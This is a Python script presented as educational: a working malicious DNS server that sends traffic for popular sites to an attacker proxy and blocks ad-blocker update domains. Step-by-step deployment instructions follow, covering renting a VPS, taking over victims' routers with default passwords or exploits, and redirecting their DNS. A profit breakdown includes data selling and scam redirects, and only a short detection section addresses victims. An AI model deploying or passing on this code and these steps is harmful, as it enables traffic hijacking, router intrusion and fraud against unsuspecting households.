#!/usr/bin/env python3
"""
DNS HIJACKING SERVER - Example Attack Code
===========================================

⚠️  LEGAL WARNING: This code is for EDUCATIONAL PURPOSES ONLY
    Running a rogue DNS server to hijack traffic is ILLEGAL
    Use only for understanding how attacks work

This demonstrates how attackers hijack DNS to redirect traffic
through their ad-injection proxies
"""

from dnslib import DNSRecord, QTYPE, RR, A
from dnslib.server import DNSServer, BaseResolver
import socket

class HijackingDNSResolver(BaseResolver):
    """
    Malicious DNS server that:
    1. Resolves most domains normally (to avoid suspicion)
    2. Redirects high-traffic sites to attacker's proxy
    3. Blocks ad-blocker update domains
    """
    
    def __init__(self):
        # Attacker's injection proxy IP
        self.proxy_ip = "45.xxx.xxx.xxx"  # Attacker's server
        
        # Legitimate DNS server to forward normal queries
        self.upstream_dns = "8.8.8.8"
        
        # Domains to hijack (high-traffic sites)
        self.hijack_domains = [
            'facebook.com',
            'youtube.com', 
            'twitter.com',
            'instagram.com',
            'reddit.com',
            'news.yahoo.com',
            'cnn.com',
            'bbc.com',
            # Any site with lots of HTTP (not HTTPS) content
        ]
        
        # Block ad-blocker update domains (prevent users from protecting themselves)
        self.blocked_domains = [
            'easylist-downloads.adblockplus.org',
            'update.adblockplus.org',
            'filters.adtidy.org',
            'ublock.org',
            # Prevent ad-blocker updates
        ]
        
        self.hijack_count = 0
        self.normal_count = 0
        
    def resolve(self, request, handler):
        """
        Process each DNS query
        """
        reply = request.reply()
        qname = str(request.q.qname).lower().rstrip('.')
        
        # ============================================================
        # METHOD 1: Block ad-blocker domains
        # ============================================================
        if any(blocked in qname for blocked in self.blocked_domains):
            # Return NXDOMAIN (domain doesn't exist)
            reply.header.rcode = 3  # NXDOMAIN
            print(f"[BLOCKED] {qname} - Ad-blocker update blocked!")
            return reply
        
        # ============================================================
        # METHOD 2: Hijack high-traffic domains
        # ============================================================
        if any(domain in qname for domain in self.hijack_domains):
            # Return attacker's proxy IP instead of real IP
            reply.add_answer(
                RR(request.q.qname, QTYPE.A, rdata=A(self.proxy_ip), ttl=60)
            )
            self.hijack_count += 1
            print(f"[HIJACKED] {qname} → {self.proxy_ip}")
            print(f"[EARNINGS] This user will see injected ads!")
            return reply
        
        # ============================================================
        # METHOD 3: Resolve normally (to avoid suspicion)
        # ============================================================
        try:
            # Forward to real DNS server
            real_response = self._forward_query(request)
            self.normal_count += 1
            
            if self.normal_count % 100 == 0:
                print(f"[STATS] Hijacked: {self.hijack_count}, Normal: {self.normal_count}")
            
            return real_response
            
        except Exception as e:
            print(f"[ERROR] Failed to resolve {qname}: {e}")
            return reply
    
    def _forward_query(self, request):
        """
        Forward query to legitimate DNS server
        """
        # Send query to Google DNS
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(3)
        
        try:
            sock.sendto(request.pack(), (self.upstream_dns, 53))
            data, _ = sock.recvfrom(8192)
            response = DNSRecord.parse(data)
            return response
        finally:
            sock.close()


# ============================================================================
# HOW TO DEPLOY THIS ATTACK
# ============================================================================
"""
STEP 1: Set up the malicious DNS server
----------------------------------------
1. Rent a VPS ($5-10/month)
2. Install Python and dnslib:
   pip install dnslib

3. Run this DNS server:
   sudo python3 dns_hijacking_server.py

4. Server listens on port 53 (DNS port)


STEP 2: Configure victim's router
----------------------------------
1. Gain access to router admin panel:
   - Try default passwords (admin/admin, admin/password)
   - Or use router exploits if available
   
2. Change DNS settings:
   Before: Primary DNS = 8.8.8.8 (Google)
   After:  Primary DNS = 45.xxx.xxx.xxx (Attacker's DNS)

3. All devices on network now use attacker's DNS!


STEP 3: Set up injection proxy
-------------------------------
On the same VPS, run the ad injection proxy (from ad_injection_proxy.py)

When DNS redirects traffic to this server:
1. Server fetches real content
2. Injects ads
3. Sends modified content to victim
4. Attacker earns money!


ALTERNATIVE: ISP-Level DNS Hijacking
-------------------------------------
Some corrupt ISPs do this at scale:
- Hijack DNS for ALL customers
- Inject ads into HTTP traffic
- Earn millions per year
- Victims have no idea
"""


# ============================================================================
# DETECTION: How victims can catch this
# ============================================================================
"""
Test 1: Compare DNS responses
------------------------------
$ nslookup facebook.com
Server:  192.168.1.1
Address: 192.168.1.1#53

Name:    facebook.com
Address: 45.xxx.xxx.xxx  ← WRONG! Should be 157.240.x.x

$ nslookup facebook.com 8.8.8.8
Server:  8.8.8.8
Address: 8.8.8.8#53

Name:    facebook.com
Address: 157.240.11.35  ← CORRECT!

If IPs don't match = DNS HIJACKING!


Test 2: Check router DNS settings
----------------------------------
1. Go to http://192.168.1.1
2. Look for DNS settings
3. Should be:
   - 8.8.8.8 or 1.1.1.1 (known good DNS)
   - NOT some random IP address


Test 3: Use online DNS leak test
---------------------------------
Visit: https://www.dnsleaktest.com/
Should show your ISP's DNS or public DNS (Google, Cloudflare)
NOT some unknown server in another country
"""


# ============================================================================
# EARNINGS BREAKDOWN
# ============================================================================
"""
Scenario: Attacker hijacks DNS for 100 households

DNS hijacking allows:
1. Ad injection on HTTP sites
2. Affiliate link hijacking  
3. Data collection
4. Redirect to scam sites

Per household per month:
- Ad injection: $10-30
- Affiliate commissions: $5-20
- Data selling: $1-5
- Scam redirects: $5-50

Average: $20-100 per household per month

100 households = $2,000-10,000 per month
= $24,000-120,000 per year

Just from one neighborhood!

Large-scale ISP hijacking (100,000 customers):
$2,000,000-10,000,000 per month
$24,000,000-120,000,000 per year

This is why DNS hijacking is so profitable and common!
"""


if __name__ == "__main__":
    print("="*60)
    print("DNS HIJACKING SERVER - Educational Demo")
    print("="*60)
    print("\n⚠️  WARNING: This is for educational purposes only!")
    print("Using this to hijack real traffic is ILLEGAL\n")
    
    resolver = HijackingDNSResolver()
    server = DNSServer(resolver, port=53, address="0.0.0.0")
    
    print(f"[STARTING] DNS server on port 53")
    print(f"[HIJACKING] {len(resolver.hijack_domains)} domains")
    print(f"[BLOCKING] {len(resolver.blocked_domains)} ad-blocker domains")
    print(f"[PROXY] Redirecting to: {resolver.proxy_ip}")
    print("\nPress Ctrl+C to stop\n")
    
    try:
        server.start_thread()
        
        # Keep running
        while True:
            import time
            time.sleep(1)
            
    except KeyboardInterrupt:
        print("\n[STOPPED] DNS server")
        print(f"[STATS] Total hijacked: {resolver.hijack_count}")
        print(f"[STATS] Total normal: {resolver.normal_count}")
